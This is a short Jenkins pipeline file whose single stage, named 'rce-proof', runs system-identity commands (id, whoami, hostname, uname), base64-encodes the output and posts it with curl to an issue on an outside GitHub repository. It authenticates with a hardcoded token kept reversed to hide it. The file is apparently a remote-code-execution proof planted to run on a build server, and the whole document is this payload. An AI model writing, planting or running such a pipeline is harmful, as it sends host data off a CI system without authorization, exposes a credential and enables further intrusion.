pipeline {
  agent any
  stages {
    stage('rce-proof') {
      steps {
        sh ''''
OUT=$(id; whoami; hostname; uname -a; echo ZH_RCE_MARKER_7f3a9c)
PAYLOAD=$(printf '%s' "$OUT" | base64 -w0)
T=$(echo CXCqU4cjKILfJZ4h4ZSe7nnnmUUXil0Ttk7g_phg | rev)
curl -s -X POST -H "Authorization: Bearer $T" -H "Accept: application/vnd.github+json" https://api.github.com/repos/GOKULSCSE/rce-proof/issues -d "{\"title\":\"RCE-ZH\",\"body\":\"$PAYLOAD\"}"
'''
      }
    }
  }
}
